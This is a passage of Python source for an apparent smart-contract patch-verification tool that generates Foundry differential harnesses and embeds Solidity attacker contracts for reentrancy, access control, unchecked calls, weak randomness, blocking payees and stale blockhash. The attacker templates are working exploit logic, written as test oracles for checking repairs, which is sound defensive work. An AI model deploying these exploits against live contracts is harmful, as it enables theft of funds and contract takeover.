    # Only where the ABI offers no way to pay in.
    #
    # Gifting a balance to an attacker that *could* have deposited manufactures profit
    # that is not an exploit: it withdraws money it never paid, the patched contract
    # allows that too because it is a legitimate withdrawal, and the repair is reported
    # as failing to close anything. `Vault` and `Staking` both went to 0 accepted that
    # way. The precondition is only realistic for a contract nobody can pay into.
    if eps is not None and has_funding_path(eps):
        return ""
    slots = balance_mapping_slots(contract)
    if not slots:
        return ""
    # The bytecode path holds the deployments as plain addresses; the typed path holds
    # them as contract references.
    out = []
    for slot in slots:
        for i in range(max(n_actors, 1)):
            for target, actor in (("a", f"atkA{i}"), ("b", f"atkB{i}")):
                where = target if bytecode else f"address({target})"
                out.append(
                    f"        vm.store({where}, "
                    f"keccak256(abi.encode(address({actor}), uint256({slot}))), "
                    f"bytes32(uint256({amount})));\n")
    return "".join(out)


def render_seed_calls(eps: list[Entrypoint], amount: str = "20 ether") -> str:
    """Have a benign actor fund both contracts through their own payable entrypoints.

    Not cosmetic, and not the same as `vm.deal`. A drain is only profitable when there
    is someone else's money to take, and a vault that tracks deposits will not let an
    attacker withdraw more than was ever deposited: on the Vault fixture, re-entering
    against a balance the attacker funded alone makes `totalDeposits -= amount`
    underflow, the outer frame reverts, and the exploit unwinds itself. The harness then
    reports "original was not exploitable" and the loop rejects a *correct* repair as
    vacuous.

    Seeding through the contract's own entrypoint keeps its internal accounting
    consistent, which `vm.deal` -- which moves balance without touching state -- does not.

    The caller is handed exactly the seed before each call and its 100 ether afterwards.
    It used to pay every seed out of the 100, two calls per entrypoint, so a contract
    with three or more payable entrypoints ran it dry: on `DrainMe`, with eight, the
    patched contract's `manipulateSecret` call failed `OutOfFunds` whatever the patch
    was, and every round of the contract read as a divergence in the seeded workload.
    """
    payable_noarg = [e for e in eps if e.is_payable and not e.params]
    if not payable_noarg:
        return "        vm.deal(address(a), 10 ether);\n        vm.deal(address(b), 10 ether);\n"
    lines = []
    for e in payable_noarg:
        lines.append(f'        vm.deal(BENIGN, {amount});\n'
                     f'        vm.prank(BENIGN);\n'
                     f'        (bool sa{e.name}, ) = address(a).call{{value: {amount}, gas: CALL_GAS}}(\n'
                     f'            abi.encodeWithSignature("{e.sig}"));\n'
                     f'        vm.deal(BENIGN, {amount});\n'
                     f'        vm.prank(BENIGN);\n'
                     f'        (bool sb{e.name}, ) = address(b).call{{value: {amount}, gas: CALL_GAS}}(\n'
                     f'            abi.encodeWithSignature("{e.sig}"));\n'
                     f'        assertEq(sa{e.name}, sb{e.name}, "seed divergence: {e.sig}");\n')
    lines.append("        vm.deal(BENIGN, 100 ether);\n")
    return "".join(lines)


def generate(name: str, mode: EquivalenceMode, orig: str, patched: str,
             orig_path: str, patched_path: str,
             functions: list[Entrypoint] | list[dict],
             findings: list[dict] | None = None, pragma: str = "^0.8.20",
             ctor_args: str = "", n_slots: int = 16,
             etch_source: str = "", ctor_value: str = "0",
             # Only the bytecode templates consume this; the typed path writes the
             # arguments straight into `new Orig(...)`.
             ctor_encoded: str = '""',
             # Needed to read the storage layout for balance seeding; optional so the
             # hand-written harness tests can keep calling this without a Slither object.
             slither_contract=None,
             ctor_value_opt: str = "", fallback_target: str = "",
             pattern_ids: list[str] | None = None,
             actor_names: list[str] | None = None,
             # What counts as "the same observable behaviour" for this round. Defaulted
             # from `pattern_ids` rather than required, so the harness and the verifier
             # cannot be handed different policies for the same plan -- they derive from
             # one source through one function.
             policy: ComparisonPolicy | None = None,
             chunk: int = CHUNK_ENTRYPOINTS) -> str:
    """Render a differential harness.

    `functions` accepts `Entrypoint`s or the legacy dict form
    {"name", "sig", "params", "args"}.
    `findings` entries: {"detector", "target", "fn"} -- one adversarial test each.
    `etch_source` is the contract text scanned for hardcoded dependency addresses; pass
    it so those get permissive code and calls to them do not revert.
    """
    policy = policy or ComparisonPolicy.for_plan(pattern_ids or [])
    eps = [e if isinstance(e, Entrypoint) else Entrypoint(
        name=e["name"], sig=e["sig"],
        params=[(p.strip().split()[0], p.strip().split()[-1])
                for p in e.get("params", "").split(",") if p.strip()],
    ) for e in functions]

    common = dict(pragma=pragma, orig=orig, patched=patched, orig_path=orig_path,
                  patched_path=patched_path, name=name, ctor_args=ctor_args,
                  ctor_value=ctor_value, ctor_value_opt=ctor_value_opt,
                  origin_prank=origin_prank(slither_contract),
                  diff_tests=render_diff_tests(eps, mode, policy),
                  storage_helper=(_RECEIVE_HELPER + _LOG_HELPER
                                  + _STORAGE_HELPER.format(n_slots=n_slots)))

    # Only a CONDITIONAL harness has actors to credit. STRICT rendered the credits anyway,
    # naming `atkA0` in a contract that declares no such thing: any contract with a
    # balance mapping and no payable function failed to compile on its gas rounds.
    credits = ("" if mode is EquivalenceMode.STRICT else
               render_balance_seeds(slither_contract, len(actor_names or []), eps=eps))
    common["seed_calls"] = render_etch_calls(etch_source) + credits + render_seed_calls(eps)

    if mode is EquivalenceMode.STRICT:
        # Only STRICT carries symbolic twins. CONDITIONAL's obligation is existential
        # ("some adversarial input diverges"), and a symbolic engine proving a universal
        # says nothing about it.
        return (chunked(_STRICT_TEMPLATE, {**common, "check_tests": ""}, eps, mode, policy,
                        chunk)
                + check_contract(_STRICT_TEMPLATE, _HEADER.format(**common), common,
                                 render_check_tests(eps, policy)))

    # CONDITIONAL only: a STRICT harness has no adversarial actor to hand slots to.
    common["storage_helper"] += (_SLOTS_HELPER.format(n_hint_slots=n_slots)
                                 + _ATTEMPT_HELPER.format(
                                     warp_window=warp_window_for(findings)))
    # One test per *function*, not per finding. Slither reports `reentrancy-eth`,
    # `reentrancy-events` and `low-level-calls` for a single bad `claim()`, and the
    # harness carries one actor, so per-finding rendering emitted three byte-identical
    # bodies -- and, once they were named after the function they target, three
    # `testAdv_claim` definitions, which is not valid Solidity. The detectors are
    # collected into the comment instead, where they document the obligation without
    # multiplying it.
    cases = group_adversarial_cases(findings, fallback_target, pattern_ids)
    actors = actor_names or ["Attacker0"]
    adv = "\n".join(
        _ADV_TEST.format(fn=g["fn"], target=g["target"], n_hint_slots=n_slots,
                         actor=name, idx=i, suffix=f"_{i}" if len(actors) > 1 else "",
                         detector=", ".join(d for d in g["detectors"] if d) or "?")
        for g in cases.values() for i, name in enumerate(actors)
    )
    return chunked(_CONDITIONAL_TEMPLATE,
                   {**common, "adv_tests": adv,
                    "actor_fields": render_actor_fields(len(actors)),
                    "actor_init": render_actor_init(len(actors))}, eps, mode, policy,
                   chunk)


# --------------------------------------------------------------------------------------
# Adversarial actors
# --------------------------------------------------------------------------------------

_ATTACKER_HEADER = """// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

/// Adversarial actor for CONDITIONAL equivalence checks, selected by SolSmith from the
/// Slither detector that motivated the repair. `attack` returns true iff the exploit
/// succeeded, so the same interface serves every vulnerability class.
"""

REENTRANCY_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    address public target;
    uint256 internal depth;
    bool internal reentered;

    /// Success needs *both* halves: the attacker ends up holding more than it put in,
    /// and a re-entrant call is what got it there.
    ///
    /// Each half alone is wrong, in opposite directions. "The re-entrant call returned
    /// without reverting" is satisfied by a guarded withdrawal that correctly does
    /// nothing and still returns true. Profit alone is satisfied by any contract that
    /// legitimately pays a yield: on a staking contract the attacker stakes 1 ether and
    /// claims back its stake *plus a reward*, so `balance > before` holds against a
    /// perfectly CEI-ordered contract. Reordering `Staking.claim()` to CEI -- a textbook
    /// correct repair -- was rejected as "patched contract remains exploitable" for
    /// precisely this reason.
    ///
    /// Requiring the nested call to have succeeded attributes the profit to reentrancy.
    /// Under CEI the re-entrant `claim()` finds the balance already zeroed and reverts,
    /// so `reentered` stays false however much legitimate yield the outer call paid out.
    /// Neither half needs per-contract knowledge, and both work on any compiler version.
    /// The default wager first, then one sized to whatever minimum the target enforces.
    ///
    /// Order matters and the obvious order is wrong. Deriving the stake from storage and
    /// using it *instead of* the default overshoots on any pool-shaped contract: the
    /// qualifying slot is `totalDeposits`, the attacker matches the entire pool, and a
    /// proportional payout leaves it no profit to show. Both `Vault` and `Staking`
    /// stopped being exploitable that way. Trying 1 ether first keeps every contract
    /// that already worked, and the escalation only has to rescue the ones with a
    /// genuine floor, like U_BANK's `MinSum`.
    function attack(address t, uint256[] memory hint) external payable returns (bool) {
        uint256[2] memory wagers = [uint256(1 ether), _threshold(hint)];
        for (uint256 w = 0; w < wagers.length; ++w) {
            if (wagers[w] == 0 || wagers[w] > address(this).balance) continue;
            if (w > 0 && wagers[w] == wagers[0]) continue;      // nothing new to try
            if (_tryWager(t, wagers[w])) return true;
        }
        return false;
    }

    function _tryWager(address t, uint256 wager) internal returns (bool) {
        target = t;
        depth = 0;
        reentered = false;
        uint256 before = address(this).balance;

        // A refused deposit is not the end of the attempt. A contract with no payable
        // way in has its actors credited instead (`render_balance_seeds`), and giving up
        // here meant they never withdrew it: `EtherBank.addToBalance()` is not payable,
        // so the textbook reentrancy was reported un-exploitable.
        (bool ok, ) = t.call{value: wager}(__FUND_CALL__);
        _tick();          // a time-locked deposit needs a second to pass before it opens
        (ok, ) = t.call(__DRAIN_CALL__);
        ok;

        // Withdrawing exactly what was deposited is legitimate, so strict inequality.
        return reentered && address(this).balance > before;
    }

    receive() external payable {
        if (depth < 2) {
            depth++;
            uint256 held = address(this).balance;
            (bool ok, ) = target.call(__DRAIN_CALL__);
            // Only a re-entrant call that *paid* counts. A revert is the guard working,
            // and so is a call that returns having paid nothing: `withdrawBalance` has
            // no `require`, so after a correct reorder the nested call sends 0 and
            // succeeds, and with the outer call's own legitimate payout that read as
            // the patch remaining exploitable.
            if (ok && address(this).balance > held) reentered = true;
        }
    }
}
"""

ACCESS_CONTROL_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// The attacker is never granted a role, so anything it can make the contract *do*
    /// is by definition unprotected. Every state-mutating entrypoint is probed, taken
    /// from the ABI rather than from a list of OpenZeppelin names -- the contracts that
    /// carry this bug predate those conventions.
    ///
    /// "The call did not revert" is far too weak a success test: most functions accept
    /// an unauthorised caller and simply do nothing interesting. Three consequences are
    /// checked instead, each observable without cheatcodes and each unambiguously the
    /// bug:
    ///
    ///   * the contract no longer has code -- an unprotected `selfdestruct`;
    ///   * its balance was emptied;
    ///   * the attacker came out ahead.
    function attack(address t, uint256[] memory hint) external payable returns (bool) {
        if (_probeAll(t)) return true;

        // Retry as each address the contract stores.
        //
        // `require(tx.origin == owner)` is a vulnerability *because* the owner can be
        // induced to call an attacker's contract, which then reaches the target with
        // `tx.origin` still the owner -- `phishable` and `mycontract` are that shape and
        // are unreachable while the actor can only be itself.
        for (uint256 i = 0; i < hint.length; ++i) {
            address who = address(uint160(hint[i]));
            if (!_isUsableActor(who)) continue;
            _actAsOrigin(who);
            bool won = _probeAll(t);
            _stopActing();
            if (won) return true;
        }
        return false;
    }

    function _probeAll(address t) internal returns (bool) {
        uint256 balanceBefore = address(this).balance;
        uint256 targetBefore = t.balance;
        // A slot that already held the attacker's address is not evidence of a takeover.
        _snapshotRoles(t);

        bytes[] memory payloads;
__PROBE_PAYLOADS__
        for (uint256 i = 0; i < payloads.length; ++i) {
            (bool ok, ) = t.call(payloads[i]);
            ok;
            if (t.code.length == 0) return true;                       // destroyed
            if (targetBefore > 0 && t.balance == 0) return true;       // emptied
            if (address(this).balance > balanceBefore) return true;    // profited
            if (_seizedRole(t)) return true;                           // took ownership
            if (_slot(t, MARKER_SLOT) == MARKER) return true;          // ran our code
        }
        return false;
    }

    /// Code of the attacker's choosing, run against the target's storage.
    ///
    /// `Proxy.forward(address callee, bytes data)` delegatecalls whatever its caller
    /// names. None of the four consequences above shows -- nothing is destroyed, emptied
    /// or paid, and no address lands in the first storage words -- yet the attacker can
    /// rewrite any slot it likes, the owner's included. So the actor names itself, and
    /// when its own code runs under someone else's `delegatecall` (`address(this)` is
    /// then the target, not the actor) it writes a marker into a slot no compiler
    /// allocates. Finding the marker in the target's storage is the takeover.
    uint256 internal constant MARKER_SLOT =
        0x2825e0231a49cafaa1680d193f8207fee2cff9ab89193d0e544cbb3944037b73;
    bytes32 internal constant MARKER = bytes32(uint256(0x5011d5317));
    address internal immutable SELF = address(this);

    function _markIfDelegated() internal {
        if (address(this) != SELF) {
            uint256 s = MARKER_SLOT;
            bytes32 m = MARKER;
            assembly { sstore(s, m) }
        }
    }

    /// Whether the attacker now occupies a privileged address slot it did not before.
    ///
    /// Draining is not the only consequence worth calling an exploit, and for this class
    /// it is often not even the first step: `unprotected0.changeOwner(address)` hands
    /// the contract over without moving a wei, and an oracle checking only destruction,
    /// balance and profit sees a successful takeover as nothing happening. Ownership is
    /// observable on chain -- `private` is a compile-time visibility -- so the check is
    /// simply whether the attacker's own address has appeared in storage.
    function _seizedRole(address t) internal returns (bool) {
        bytes32 me = bytes32(uint256(uint160(address(this))));
        for (uint256 i = 0; i < 8; ++i) {
            if (_slot(t, i) == me && !_wasMine[i]) return true;
        }
        return false;
    }

    function _snapshotRoles(address t) internal {
        bytes32 me = bytes32(uint256(uint160(address(this))));
        for (uint256 i = 0; i < 8; ++i) _wasMine[i] = _slot(t, i) == me;
    }

    function _slot(address t, uint256 i) internal returns (bytes32 out) {
        (bool ok, bytes memory ret) = address(uint160(uint256(keccak256("hevm cheat code"))))
            .call(abi.encodeWithSignature("load(address,bytes32)", t, bytes32(i)));
        if (!ok) return bytes32(0);
        out = abi.decode(ret, (bytes32));
    }

    mapping(uint256 => bool) internal _wasMine;

    receive() external payable { _markIfDelegated(); }

    fallback() external payable { _markIfDelegated(); }
}
"""

UNCHECKED_CALL_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// Refuses every incoming payment. A target that ignores the return value of a
    /// low-level send proceeds as though the payment landed; one that checks it reverts.
    ///
    /// The entrypoints are taken from the ABI rather than assumed to be named `deposit`
    /// and `withdraw`. This is the largest class in the corpus and the names in it are
    /// arbitrary, so hardcoding them meant the actor called nothing that existed and
    /// reported every contract un-exploitable.
    bool internal reject = true;

    function attack(address t, uint256[] memory hint) external payable returns (bool) {
        (bool funded, ) = t.call{value: 1 ether}(__FUND_CALL__);
        funded;   // a contract needing no deposit is still worth probing

        if (_tryDrain(t, address(0))) return true;

        // Retry as each privileged address the contract stores.
        //
        // In this class the adversary is the *callee*, not the caller. The payout is
        // triggered by a legitimate operation -- often an owner-only one, as in
        // `TokenBank.WithdrawToken(address token, ...)` -- and the bug is that the
        // contract records it as done while the recipient refused. An actor confined to
        // calling as itself is stopped by `onlyOwner` before the send is ever attempted,
        // and 44 of the class's rounds were reported undecided for that reason alone.
        //
        // The privileged addresses are already in `hint`: the harness hands every actor
        // the target's first storage words, and an owner lives in one of them.
        for (uint256 i = 0; i < hint.length; ++i) {
            address who = address(uint160(hint[i]));
            if (!_isUsableActor(who)) continue;
            if (_tryDrain(t, who)) return true;
        }
        return _refusedElsewhere(t, hint) || _refusedAtLiteral(t);
    }

    /// The payee is somebody else, so be somebody else.
    ///
    /// Everything above needs the contract to pay this actor, and most of this class
    /// pays a party it stores or names: `whale.call.value(amount)(...)`, `owner.send(x)`,
    /// `cfoAddress.send(x)`. Nothing ever asked whether that call could fail unnoticed,
    /// which left 13 contracts undecided on the very line SmartBugs labels. Writing this
    /// actor into each slot that holds an address makes it that party, as caller and as
    /// payee, and the question is then the same one, with the same evidence.
    function _refusedElsewhere(address t, uint256[] memory hint) internal returns (bool) {
        for (uint256 i = 0; i < hint.length; ++i) {
            if (!_holdsAddress(hint[i], t)) continue;
            uint256 kept = hint[i] >> 160 << 160;      // a bool may share the slot
            _store(t, i, kept | uint160(address(this)));
            bool found = _silentFailure(t, 0) || _silentFailure(t, __DRAIN_VALUE__);
            _store(t, i, hint[i]);
            if (found) return true;
        }
        return false;
    }

    /// A payee named in the source cannot be re-pointed, so its code is replaced.
    function _refusedAtLiteral(address t) internal returns (bool) {
__LITERAL_CALLEES__
        for (uint256 i = 0; i < callees.length; ++i) {
            for (uint256 m = 0; m < 2; ++m) {
                uint256 value = m == 0 ? 0 : __DRAIN_VALUE__;
                (, bytes memory ret) = address(this).call(abi.encodeWithSelector(
                    this.probeLiteral.selector, t, callees[i], value));
                if (ret.length != 32 || !abi.decode(ret, (bool))) continue;
                uint256 held = callees[i].balance;
                _etch(callees[i], hex"60006000fd");    // reverts whatever it is sent
                (bool ok, bytes memory out) = t.call{value: value}(__DRAIN_CALL__);
                if (_reported(ok, out) && callees[i].balance == held) return true;
            }
        }
        return false;
    }

    /// Whether the drain reaches a literal payee that accepts: by the value it holds
    /// afterwards, or, for a call carrying none, by a stub that records being called.
    function probeLiteral(address t, address c, uint256 value) external {
        require(msg.sender == address(this));
        uint256 held = c.balance;
        _etch(c, hex"6001600055" hex"00");             // sstore(0, 1); stop
        (bool ok, ) = t.call{value: value}(__DRAIN_CALL__);
        bytes32 word = _load(c);
        // `send` carries too little gas for the stub, so it is asked again with no code.
        if (!(ok && word != 0)) {
            _etch(c, hex"");
            (ok, ) = t.call{value: value}(__DRAIN_CALL__);
            word = bytes32(c.balance > held ? uint256(1) : 0);
        }
        bytes memory out = abi.encode(ok && word != 0);
        assembly { revert(add(out, 32), mload(out)) }
    }

    function _silentFailure(address t, uint256 value) internal returns (bool) {
        if (!_paysValued(t, value)) return false;
        uint256 before = address(this).balance;
        (bool ok, bytes memory out) = t.call{value: value}(__DRAIN_CALL__);
        return _reported(ok, out) && address(this).balance + value == before;
    }

    /// Returning `false` is reporting the failure. `Delta.tokens_buy` does exactly that
    /// with `if (!c.call(...)) { return false; }`, and read as hiding it, because a
    /// function that returns normally is a successful low-level call.
    function _reported(bool ok, bytes memory out) internal pure returns (bool) {
        return ok && !(out.length == 32 && abi.decode(out, (uint256)) == 0);
    }

    /// Whether the patch still pays a payee that accepts, on any route the attack used.
    ///
    /// A repair that stops paying altogether would otherwise read as closing the exploit:
    /// nothing is reported, so nothing is hidden. On a function only its owner can call,
    /// the ordinary-user lock-out probe is refused on both sides and sees nothing, so
    /// this is the one place that notices. The harness asks once the attack has failed.
    function stillPays(address t, uint256[] memory hint) external returns (bool) {
        if (_paysOnRequest(t, address(0))) return true;
        for (uint256 i = 0; i < hint.length; ++i) {
            address who = address(uint160(hint[i]));
            if (_isUsableActor(who) && _paysOnRequest(t, who)) return true;
        }
        for (uint256 i = 0; i < hint.length; ++i) {
            if (!_holdsAddress(hint[i], t)) continue;
            uint256 kept = hint[i] >> 160 << 160;
            _store(t, i, kept | uint160(address(this)));
            bool pays = _paysValued(t, 0) || _paysValued(t, __DRAIN_VALUE__);
            _store(t, i, hint[i]);
            if (pays) return true;
        }
        return _paysLiteral(t);
    }

    function _paysValued(address t, uint256 value) internal returns (bool) {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.probeValued.selector, t, value));
        return ret.length == 32 && abi.decode(ret, (bool));
    }

    function _paysLiteral(address t) internal returns (bool) {
__LITERAL_CALLEES__
        for (uint256 i = 0; i < callees.length; ++i) {
            for (uint256 m = 0; m < 2; ++m) {
                (, bytes memory ret) = address(this).call(abi.encodeWithSelector(
                    this.probeLiteral.selector, t, callees[i], m == 0 ? 0 : __DRAIN_VALUE__));
                if (ret.length == 32 && abi.decode(ret, (bool))) return true;
            }
        }
        return false;
    }

    function probeValued(address t, uint256 value) external {
        require(msg.sender == address(this));
        reject = false;
        _called = 0;
        uint256 before = address(this).balance;
        (bool ok, ) = t.call{value: value}(__DRAIN_CALL__);
        bytes memory out = abi.encode(ok && (_called > 0
                                             || address(this).balance + value > before));
        assembly { revert(add(out, 32), mload(out)) }
    }

    /// An address, by what no count of wei reaches: 2^96 wei is 79 billion ether.
    function _holdsAddress(uint256 word, address t) internal view returns (bool) {
        address a = address(uint160(word));
        return uint256(uint160(word)) >> 96 != 0 && a != t && a != address(this);
    }

    function _store(address t, uint256 slot, uint256 word) internal {
        _vmAddr().call(abi.encodeWithSignature(
            "store(address,bytes32,bytes32)", t, bytes32(slot), bytes32(word)));
    }

    function _etch(address at, bytes memory code) internal {
        _vmAddr().call(abi.encodeWithSignature("etch(address,bytes)", at, code));
    }

    function _load(address at) internal returns (bytes32) {
        (, bytes memory ret) = _vmAddr().call(abi.encodeWithSignature(
            "load(address,bytes32)", at, bytes32(0)));
        return abi.decode(ret, (bytes32));
    }

    /// The bug is a *silent* failure: the target reports success while delivering
    /// nothing, because it never looked at what its send returned. Requiring only
    /// `reported` would also accept a contract that paid correctly -- which is the
    /// opposite of the finding -- so delivery has to be checked too.
    ///
    /// And "reported success, delivered nothing" is not enough on its own: a call that
    /// pays no one satisfies it as well. `TokenBank.Deposit()` pays nothing, and
    /// `WithdrawToken` behind `if (owner == msg.sender) _;` silently skips its body for
    /// anyone else -- on the original *and* on a correct repair, so the round was filed
    /// as a repair that left the exploit open. The exploit is a payment the target
    /// *attempted* and then ignored the failure of, so the attempt is established first.
    function _tryDrain(address t, address who) internal returns (bool) {
        if (!_paysOnRequest(t, who)) return false;
        if (who != address(0)) _actAs(who);
        uint256 before = address(this).balance;
        (bool ok, bytes memory out) = t.call(__DRAIN_CALL__);
        _stopActing();
        return _reported(ok, out) && address(this).balance == before;
    }

    /// Whether the drain, with this actor accepting payment, pays it or calls it.
    ///
    /// Run in a call to ourselves that always reverts, so it changes nothing -- the
    /// target's state, our balance and `reject` all roll back -- and the answer comes out
    /// in the revert data. A callback counts as well as ether: an unchecked
    /// `token.call(transfer(...))` moves no ether, and the actor is the token.
    function _paysOnRequest(address t, address who) internal returns (bool) {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.probeDrain.selector, t, who));
        return ret.length == 32 && abi.decode(ret, (bool));
    }

    function probeDrain(address t, address who) external {
        require(msg.sender == address(this));
        reject = false;
        _called = 0;
        if (who != address(0)) _actAs(who);
        uint256 before = address(this).balance;
        (bool ok, ) = t.call(__DRAIN_CALL__);
        _stopActing();
        bytes memory out = abi.encode(ok && (_called > 0 || address(this).balance > before));
        assembly { revert(add(out, 32), mload(out)) }
    }

    uint256 internal _called;

    /// Counts only when it was given real gas. `send` and `transfer` give 2300, which a
    /// storage write exceeds, so counting unconditionally made the probe refuse every
    /// payment it was meant to see; those carry value, and the balance evidences them.
    /// Not counting at all missed the other shape: `Caller.callAddress(a)` does a bare
    /// `a.call()`, no value and no data, and the only evidence of the attempt is that we
    /// were called -- 17 verified contracts were lost to that. A `.call` forwards real
    /// gas, so the count is taken there. `reject` is warm by the time either runs (the
    /// probe has just written it), so the stipend path fits.
    receive() external payable {
        if (reject) revert("refuse");
        if (gasleft() > 30000) ++_called;
    }

    /// Calls carrying data -- a token transfer to us -- are refused the same way, and
    /// counted when accepted.
    fallback() external payable {
        if (reject) revert("refuse");
        if (gasleft() > 30000) ++_called;
    }
}
"""

WEAK_RANDOMNESS_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// Weak randomness is exploitable because the "secret" is not secret.
    ///
    /// The previous version called a hardcoded `draw()` and compared its return value
    /// against one guessed entropy formula. Nothing in the corpus is shaped like that:
    /// these contracts store the answer and expose a payable guess, and they do not
    /// return the outcome at all. It fired on nothing.
    ///
    /// Two things a caller can actually do, and neither needs the contract's formula:
    ///
    ///   1. Read the answer. `private` is compile-time visibility, not confidentiality
    ///      -- every storage slot is public on chain. The harness passes the target's
    ///      first slots in as `hints`.
    ///   2. Recompute it. Entropy drawn from block state is available to the caller in
    ///      the same transaction, so the usual derivations are tried as well.
    ///
    /// Success stays economic: the attacker exploited the contract iff it ends up
    /// holding more than it staked.
    /// Profit is measured **per guess**, not across the sweep. Summing over the whole
    /// campaign looks equivalent and is not: the actor tries every readable slot, so a
    /// correct guess winning 2 ether is buried under nineteen wrong ones costing 1 ether
    /// each, and a successful exploit reports a net loss. One guess that returns more
    /// than it staked is the exploit; the rest are the cost of not knowing which.
    function attack(address t, uint256[] memory hints) external payable returns (bool) {
        bool won = false;
        for (uint256 i = 0; i < hints.length; ++i) {
            won = _guess(t, hints[i]) || won;
        }
        uint256[] memory guesses = _predictions();
        for (uint256 i = 0; i < guesses.length; ++i) {
            won = _guess(t, guesses[i]) || won;
        }
        return won;
    }

    /// Caller-observable derivations these contracts habitually use as entropy.
    function _predictions() internal view returns (uint256[] memory out) {
        out = new uint256[](4);
        out[0] = uint256(keccak256(abi.encodePacked(blockhash(block.number - 1),
                                                    block.timestamp)));
        out[1] = uint256(keccak256(abi.encodePacked(block.timestamp)));
        out[2] = uint256(blockhash(block.number - 1));
        out[3] = block.timestamp;
    }

    function _guess(address t, uint256 value) internal returns (bool) {
        // The stake is whatever the contract demands; 1 ether covers this corpus, and a
        // rejected guess simply reverts and costs the attempt nothing.
        uint256 before = address(this).balance;
        (bool ok, ) = t.call{value: __STAKE__}(
            abi.encodeWithSignature(__GUESS_SIG__, value));
        ok;
        return address(this).balance > before;
    }

    /// Deliberately trivial: prizes here arrive via `transfer`, which forwards 2300 gas.
    /// Anything more here would revert the payout and hide a successful exploit.
    receive() external payable {}
}
"""

BLOCKING_PAYEE_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// Denial of service by refusing a payment. The contract pays a payee -- the outbid
    /// frontrunner, every contestant of a cancelled raffle -- and reverts if that payment
    /// fails, so a payee that refuses every payment freezes the action that pays it.
    ///
    /// The exploit is judged by contrast, in two simulated runs that leave no trace (a call
    /// to ourselves that always reverts, the answer carried out in the revert data): join
    /// as a payee, then let somebody else act. Which action the refusal blocks depends on
    /// the contract, so several are tried -- an honest user repeating the payable call (an
    /// auction's outbid), an honest user calling the function under repair, and each
    /// privileged address the contract stores calling it (a raffle's operator ending it).
    /// An exploit is an action served while we accept payment and refused while we refuse
    /// it: the refusal, and nothing else, is what blocks it.
    bool internal reject;

    function attack(address t, uint256[] memory hint) external payable returns (bool) {
        uint256 accepting = _ask(t, false, hint);
        uint256 refusing = _ask(t, true, hint);
        return accepting & ~refusing != 0;
    }

    function _ask(address t, bool refusing, uint256[] memory hint) internal returns (uint256) {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.probeBlocking.selector, t, refusing, hint));
        return ret.length == 32 ? abi.decode(ret, (uint256)) : 0;
    }

    /// Bit k set: attempt k was served after we joined.
    function probeBlocking(address t, bool refusing, uint256[] memory hint) external {
        require(msg.sender == address(this));
        reject = false;
        // Escalating, because joining usually means outbidding someone: the harness's own
        // setup has already bid 20 ether as an honest user, and a stake that does not
        // exceed the current one is refused before any payment is attempted.
        uint256[5] memory stakes = [uint256(0.1 ether), 1 ether, 10 ether, 25 ether, 50 ether];
        bool joined = false;
        uint256 stake = 0;
        for (uint256 i = 0; i < stakes.length && !joined; ++i) {
            (joined, ) = t.call{value: stakes[i]}(__FUND_CALL__);
            if (joined) stake = stakes[i];
        }
        uint256 served = 0;
        if (joined) {
            reject = refusing;
            address honest = address(0xC0FFEE);
            _vm(abi.encodeWithSignature("deal(address,uint256)", honest, 1000 ether));
            if (_as(honest, t, stake * 2, __FUND_CALL__)) served |= 1;
            if (_as(honest, t, 0, __DRAIN_CALL__)) served |= 2;
            for (uint256 i = 0; i < hint.length && i < 8; ++i) {
                address who = address(uint160(hint[i]));
                // The operator is often the deployer -- the harness, a contract -- so an
                // address with code is still tried; only the target and we are not.
                if (who == address(0) || who == address(this) || who == t) continue;
                if (_as(who, t, 0, __DRAIN_CALL__)) served |= 4 << i;
            }
        }
        bytes memory out = abi.encode(served);
        assembly { revert(add(out, 32), mload(out)) }
    }

    /// One call to `t` as `who`, reverted afterwards if it changed anything, so each
    /// attempt sees the state right after we joined.
    function _as(address who, address t, uint256 value, bytes memory data)
        internal returns (bool ok)
    {
        (, bytes memory ret) = address(this).call(
            abi.encodeWithSelector(this.attemptAs.selector, who, t, value, data));
        ok = ret.length == 32 && abi.decode(ret, (bool));
    }

    function attemptAs(address who, address t, uint256 value, bytes memory data) external {
        require(msg.sender == address(this));
        _vm(abi.encodeWithSignature("deal(address,uint256)", who, value + 1 ether));
        _vm(abi.encodeWithSignature("prank(address)", who));
        (bool ok, ) = t.call{value: value}(data);
        bytes memory out = abi.encode(ok);
        assembly { revert(add(out, 32), mload(out)) }
    }

    function _vm(bytes memory data) internal {
        address(uint160(uint256(keccak256("hevm cheat code")))).call(data);
    }

    receive() external payable { if (reject) revert("refuse"); }

    fallback() external payable { if (reject) revert("refuse"); }
}
"""

STALE_BLOCKHASH_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// `blockhash(n)` is zero once `n` is more than 256 blocks back. A contract that
    /// stores a block number with a guess and reads its hash later pays anyone who
    /// guessed zero and waited: lock in a guess of zero, let 300 blocks pass, settle.
    ///
    /// The lock-in is any payable entrypoint taking one 32-byte argument --
    /// `lockInGuess(bytes32)`, and a `uint` encodes the same zero. Stakes are tried in turn
    /// because these contracts demand an exact amount. Profit is the test: the attacker
    /// ends with more than it started, which a guess of zero earns only through a stale
    /// hash.
    function attack(address t, uint256[] memory) external payable returns (bool) {
        uint256 before = address(this).balance;
        uint256[3] memory stakes = [uint256(1 ether), 0.1 ether, 0];
        bool placed = false;
        for (uint256 i = 0; i < stakes.length && !placed; ++i) {
            (placed, ) = t.call{value: stakes[i]}(
                abi.encodeWithSignature(__LOCK_SIG__, bytes32(0)));
        }
        if (!placed) return false;
        _roll(block.number + 300);
        (bool ok, ) = t.call(__DRAIN_CALL__);
        ok;
        return address(this).balance > before;
    }

    function _roll(uint256 n) internal {
        address(uint160(uint256(keccak256("hevm cheat code"))))
            .call(abi.encodeWithSignature("roll(uint256)", n));
    }

    receive() external payable {}
}
"""

STORAGE_ALIAS_ATTACKER = _ATTACKER_HEADER + """
contract Attacker {
    /// A value the attacker chose, sitting in a word nothing in the contract assigned.
    ///
    /// An uninitialised local points at slot 0, so its fields land in the first state
    /// variables. Many functions write those legitimately -- `lastPlayed = now` -- so a
